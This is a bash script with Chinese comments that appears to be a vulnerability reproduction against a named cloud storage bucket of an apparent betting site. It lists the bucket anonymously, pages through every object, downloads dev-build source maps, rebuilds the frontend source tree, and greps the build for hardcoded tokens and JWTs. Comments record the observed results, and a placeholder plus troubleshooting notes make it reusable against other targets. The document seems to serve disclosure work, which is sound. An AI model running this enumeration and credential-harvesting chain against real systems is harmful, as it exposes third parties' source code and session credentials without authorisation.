#!/usr/bin/env bash
# GCS 桶匿名列举 → dev 构建 sourcemap / 硬编码测试 Token 全链复现
# 目标形态：站点静态资产直接引用 https://storage.googleapis.com/<bucket>/...（桶名可从页面/JS/网络面板直接提取）
# 前置条件：零凭据，公网匿名即可。全程只读 GET，零写入（公共写权限不测试，避免污染目标）
# 判据核心：GET /?list-type=2 返回 200 + <ListBucketResult> = 匿名 storage.objects.list 放行

BUCKET="esportsbull-assets"   # 替换为目标桶名
BASE="https://storage.googleapis.com/${BUCKET}"
UA="<ARTEX_UA>"

# ① 一发定性：桶是否允许匿名列举
curl -s -A "$UA" "${BASE}?list-type=2&max-keys=20"
# → 200, content-type: application/xml; charset=UTF-8
#   <?xml version='1.0' encoding='UTF-8'?><ListBucketResult xmlns='http://doc.s3.amazonaws.com/2006-03-01'>
#   <Name>...</Name><KeyCount>20</KeyCount><MaxKeys>20</MaxKeys><IsTruncated>true</IsTruncated>
#   <Contents><Key>dev/mobile/assets/fonts/....woff2</Key>...      ⇒ 开放，直接进入 ②
# → <Error><Code>AccessDenied</Code>                              ⇒ 匿名 list 关闭（可能仅对象 get 开放，改打单对象）

# ② 全量翻页：max-keys=1000，取 <NextContinuationToken> 作 continuation-token 头，直到 IsTruncated=false
curl -s -A "$UA" "${BASE}?list-type=2&max-keys=1000" > page_1.xml
TOKEN=$(grep -o '<NextContinuationToken>[^<]*</NextContinuationToken>' page_1.xml | sed 's/<[^>]*>//g')
curl -s -A "$UA" -H "continuation-token: ${TOKEN}" "${BASE}?list-type=2&max-keys=1000" > page_2.xml
# 本案实测：page1=1000 / page2=1000 / page3=213，IsTruncated=false ⇒ 共 2213 个对象

# ②b 顶层前缀画像：delimiter=/ 看桶的第一层目录，非生产前缀（dev/stg/uat）是高价值区
curl -s -A "$UA" "${BASE}?list-type=2&delimiter=/&max-keys=100" | grep -o '<Prefix>[^<]*</Prefix>'
# ⇒ dev/  prod/  stg/   （计数：dev=739、prod=737、stg=737）

# ③ 高价值对象下载：优先 dev 前缀下的 *.js.map（webpack 构建漏进公开桶的 source map）
curl -s -A "$UA" "${BASE}/dev/web/index.js.map" -o dev_web_index.js.map -w '%{http_code} %{size_download}\n'
# ⇒ 200 9992019；JSON: {"version":3,"file":"index.js","sources":[395 条],"sourcesContent":[395 份源码全文]}
#    sources 首条形如 webpack://membersite.ui/./src/actions/BetActions.js —— 完整前端源码树
curl -s -A "$UA" "${BASE}/dev/mobile/index.js.map" -o dev_mobile_index.js.map
# ⇒ 200 9012922，sources=383

# ④ sourcemap 源码还原：把 sourcesContent 内嵌源码逐个落盘
python3 - <<'PY'
import json, os
m = json.load(open('dev_web_index.js.map'))
for src, code in zip(m['sources'], m['sourcesContent']):
    if not code:
        continue
    p = src.replace('webpack://', '').lstrip('/')
    os.makedirs(os.path.dirname(p), exist_ok=True)
    open(p, 'w').write(code)
PY

# ⑤ 构建产物硬编码凭据 grep（index.html / 配置 JSON）
curl -s -A "$UA" "${BASE}/dev/web/index.html" > dev_web_index.html
grep -oE "data-token='[^']{8,}'|data-user-token='[^']{8,}'" dev_web_index.html
# ⇒ 命中硬编码 data-token 与 data-user-token（后者为 w2etest2 测试账号 JWT，exp 2024-06-15，均已过期）
#    拿到后先解 JWT payload 看 exp/sub：过期则价值降级为「测试凭据进公开桶」的工程习惯证据；未过期则是活会话

# ⑥ 阴性对照（定边界，防报告夸大）
curl -s -o /dev/null -w '%{http_code}\n' -A "$UA" "${BASE}/prod/web/index.js.map"    # ⇒ 404（prod 不含 map，仅 dev 泄露）
curl -s -o /dev/null -w '%{http_code}\n' -A "$UA" "${BASE}?acl"                      # ⇒ 403 AccessDenied（桶级元数据仍拒绝）
curl -s -o /dev/null -w '%{http_code}\n' -A "$UA" "https://storage.googleapis.com/storage/v1/b/${BUCKET}"  # ⇒ 401（同因）
# 影响边界（本案）：泄露=前端全量源码(sourcemap)、内部 dev/staging 主机名、已过期测试凭据；未直接获得会员/资金数据；无公开写路径

# 失败时常见原因：
# - AccessDenied / NoSuchBucket：桶未开匿名 list → 退而验证单对象匿名 GET（直接 GET 对象路径看 200/403）
# - 大桶翻页中途断连/限速：降 max-keys、加 --limit-rate 与 sleep 节流后重试
# - 区域桶（非 multi-region）：域名换 storage.<region>.rep.googleapis.com，参数不变
# - JSON API 等价面：GET /storage/v1/b/<bucket>/o?maxResults=1000&pageToken=... 同样可枚举（本案两 API 均开放）
